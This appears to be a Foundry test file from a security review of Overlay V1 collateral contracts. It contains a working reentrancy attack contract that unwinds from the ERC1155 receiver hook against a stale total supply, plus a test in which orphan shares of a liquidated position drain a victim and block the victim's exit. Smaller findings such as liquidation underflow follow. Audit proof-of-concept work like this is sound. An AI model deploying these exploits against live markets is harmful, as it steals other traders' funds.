// SPDX-License-Identifier: MIT
pragma solidity 0.8.7;

import "./ReviewCBase.sol";

contract ReentrantBuilder {
    OverlayV1OVLCollateral public coll;
    address public market;
    OverlayTokenNew public tok;
    bool public armed;
    uint public reentrantShares;
    uint public posId;

    constructor(OverlayV1OVLCollateral _c, address _m, OverlayTokenNew _t) {
        coll = _c; market = _m; tok = _t;
        _t.approve(address(_c), type(uint256).max);
    }

    function attack(uint x, uint y) external {
        posId = coll.build(market, x, 1, true, 0);      // creates position P, totalSupply(P) = X
        reentrantShares = coll.balanceOf(address(this), posId);
        armed = true;
        coll.build(market, y, 1, true, 0);              // same block/side/leverage -> same P
        armed = false;
    }

    function exit() external {
        coll.unwind(posId, coll.balanceOf(address(this), posId));
    }

    function onERC1155Received(address, address, uint256 id, uint256, bytes calldata) external returns (bytes4) {
        if (armed) {
            armed = false;
            // balance already X+Y, but ERC1155Supply.totalSupply(P) is still X
            coll.unwind(id, reentrantShares);
        }
        return this.onERC1155Received.selector;
    }
}

contract ReviewC_Reentrancy is ReviewCBase {

    function setUp() public { _setUp(); }

    /// C-04: OZ 4.3.2 ERC1155Supply updates totalSupply after the receiver hook. Unwinding from the
    /// hook of a second build into the same pooled position divides by the stale (smaller) supply and
    /// pays the attacker the whole position for part of its shares; the left-over shares then claim
    /// open interest that belongs to other longs.
    function test_C04_erc1155SupplyReentrancy() public {
        // victim long
        vm.prank(bob);
        uint idB = coll.build(address(market), 10000e18, 1, true, 0);
        _next(60);

        ReentrantBuilder atk = new ReentrantBuilder(coll, address(market), tok);
        tok.mint(address(atk), 2000e18);
        uint start = tok.balanceOf(address(atk));

        atk.attack(1000e18, 1000e18);
        _next(60);
        atk.exit();

        uint end = tok.balanceOf(address(atk));
        // an honest round trip at 1x with spread+fees loses ~1.4%; the attacker ends with a profit
        assertTrue(end > start + 800e18, "no profit");

        // bob's open interest has been diluted: his position is worth far less than 10000
        uint vB = coll.value(idB);
        assertTrue(vB < 9200e18, "bob not harmed");
    }

    /// Control: the same two builds by a contract that does not re-enter lose money.
    function test_C04_control_noReentry() public {
        vm.prank(bob);
        uint idB = coll.build(address(market), 10000e18, 1, true, 0);
        _next(60);
        vm.prank(carol);
        uint idC = coll.build(address(market), 1000e18, 1, true, 0);
        vm.prank(carol);
        coll.build(address(market), 1000e18, 1, true, 0);
        _next(60);
        uint s = coll.balanceOf(carol, idC);
        uint before = tok.balanceOf(carol);
        vm.prank(carol);
        coll.unwind(idC, s);
        assertTrue(tok.balanceOf(carol) - before < 2000e18, "control profits");
        assertTrue(coll.value(idB) > 9800e18, "control harms bob");
    }
}

contract ReviewC_LiquidatedReuse is ReviewCBase {

    function setUp() public { _setUp(); }

    /// C-03: a liquidated pooled position keeps cost and its ERC1155 supply, and stays the "current"
    /// position id for (market, side, leverage) until the next price point. A build later in the same
    /// block is pooled into it: orphan shares claim part of the new trader's position, and after they
    /// exit the new trader's own unwind reverts with OVLV1:liquidated.
    function test_C03_buildIntoLiquidatedPosition() public {
        // attacker (carol) opens 20x long; at spread 0.573% and MM 6% it is liquidatable at once
        vm.prank(carol);
        uint id = coll.build(address(market), 1000e18, 20, true, 0);
        vm.prank(carol);
        coll.liquidate(id, carol);
        (, , , , uint oiSharesAfterLiq, , uint costAfterLiq) = coll.positions(id);
        assertTrue(oiSharesAfterLiq == 0 && costAfterLiq > 0, "liq state");

        // victim (bob) builds the same side/leverage in the same block
        vm.prank(bob);
        uint idB = coll.build(address(market), 1000e18, 20, true, 0);
        assertTrue(idB == id, "not pooled into liquidated position");

        _next(60);
        // carol's orphan shares (from the liquidated position) unwind against bob's open interest
        uint sC = coll.balanceOf(carol, id);
        uint cBefore = tok.balanceOf(carol);
        vm.prank(carol);
        coll.unwind(id, sC);
        assertTrue(tok.balanceOf(carol) > cBefore + 300e18, "carol got nothing from bob");

        // bob cannot exit at all
        uint sB = coll.balanceOf(bob, id);
        assertTrue(sB > 0, "bob has shares");
        vm.prank(bob);
        (bool ok, ) = address(coll).call(abi.encodeWithSelector(coll.unwind.selector, id, sB));
        assertTrue(!ok, "bob exited");
    }
}

contract ReviewC_Seen is ReviewCBase {

    function setUp() public { _setUp(); }

    /// seen: builds in the market's deployment block land in sentinel position 0 (market = address(0)).
    function test_seen_deployBlockBuildLocksFunds() public {
        OverlayV1UniswapV3MarketZeroLambdaShim m2 = new OverlayV1UniswapV3MarketZeroLambdaShim(
            address(ms), address(ovlFeed), address(marketFeed), WETH, WETH, 1e18, 3600, 600, 5e18);
        m2.setEverything(343454218783234, 0.00573e18, 600, 0, 800000e18, 26320e18, 2592000, 86400);
        ms.initializeMarket(address(m2));
        coll.setMarketInfo(address(m2), 0.06e18, 0.5e18, 100);
        m2.addCollateral(address(coll));
        vm.prank(alice);
        uint id = coll.build(address(m2), 1000e18, 1, true, 0);
        assertTrue(id == 0, "not sentinel");
        _next(60);
        uint s = coll.balanceOf(alice, id);
        vm.prank(alice);
        (bool ok, ) = address(coll).call(abi.encodeWithSelector(coll.unwind.selector, id, s));
        assertTrue(!ok, "unwind worked");
    }

    /// seen: changing pbnj reprices the entry of every open position (spread applied at read time).
    function test_seen_spreadChangeIsRetroactive() public {
        vm.prank(alice);
        uint id = coll.build(address(market), 1000e18, 10, true, 0);
        _next(60);
        uint v0 = coll.value(id);
        market.setSpread(0.02e18);
        uint v1 = coll.value(id);
        assertTrue(v1 < v0, "value unchanged");
    }

    /// seen: a high-leverage position below maintenance but worth more than its cost cannot be
    /// liquidated (pos.cost - _value underflows).
    function test_seen_liquidateUnderflowsWhenValueAboveCost() public {
        vm.prank(alice);
        uint id = coll.build(address(market), 1000e18, 100, true, 0);
        _next(60);
        marketFeed.setTick(500); // ~ +5%
        _next(4000);             // let both TWAPs catch up
        uint v = coll.value(id);
        (, , , , , , uint cost) = coll.positions(id);
        assertTrue(v > cost, "value not above cost");
        (bool ok, bytes memory err) = address(coll).call(abi.encodeWithSelector(coll.liquidate.selector, id, bob));
        assertTrue(!ok, "liquidated");
        err;
    }

    /// seen: setOVL does not reach the collateral manager / markets, which cache ovl as immutable.
    function test_seen_setOVLNotPropagated() public {
        OverlayTokenNew t2 = new OverlayTokenNew();
        ms.setOVL(address(t2));
        assertTrue(address(coll.ovl()) == address(tok), "collateral followed");
        assertTrue(market.ovl() == address(tok), "market followed");
    }
}
